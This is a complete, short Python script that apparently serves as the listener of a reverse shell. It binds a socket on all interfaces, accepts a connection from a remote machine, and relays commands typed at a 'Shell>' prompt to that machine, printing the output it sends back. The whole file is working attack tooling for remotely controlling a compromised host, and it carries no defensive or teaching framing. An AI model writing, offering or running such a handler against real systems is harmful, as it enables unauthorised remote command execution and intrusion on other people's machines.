from colorama import Fore
import socket, readline
def start_server(port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    print(Fore.GREEN + f'[*] Listening on port {port}')

    s.bind(('0.0.0.0', port))

    s.listen(1)

    conn, addr = s.accept()

    print(Fore.GREEN + f'[*] Connection from {addr}')
    while True:
        try:
            command = str(input('Shell> ')).strip()
            if not command:
                continue
            if command.lower() in ('exit', 'quit'):
                print(Fore.YELLOW + '[*] Closing connection...')
                conn.close()
                break
            conn.sendall(command.encode())
            output = conn.recv(6096)
            if not output:
                print(Fore.RED + '[!] Connection terminated')
                break
            print(output.decode(errors='replace'))
        except ConnectionAbortedError:
            print(Fore.RED + '[!] Connection aborted')
        except ConnectionResetError:
            print(Fore.RED + '[!] Connection was reset')
        except Exception as e:
            print(Fore.RED + f"[!] Unexpected error: {e}")
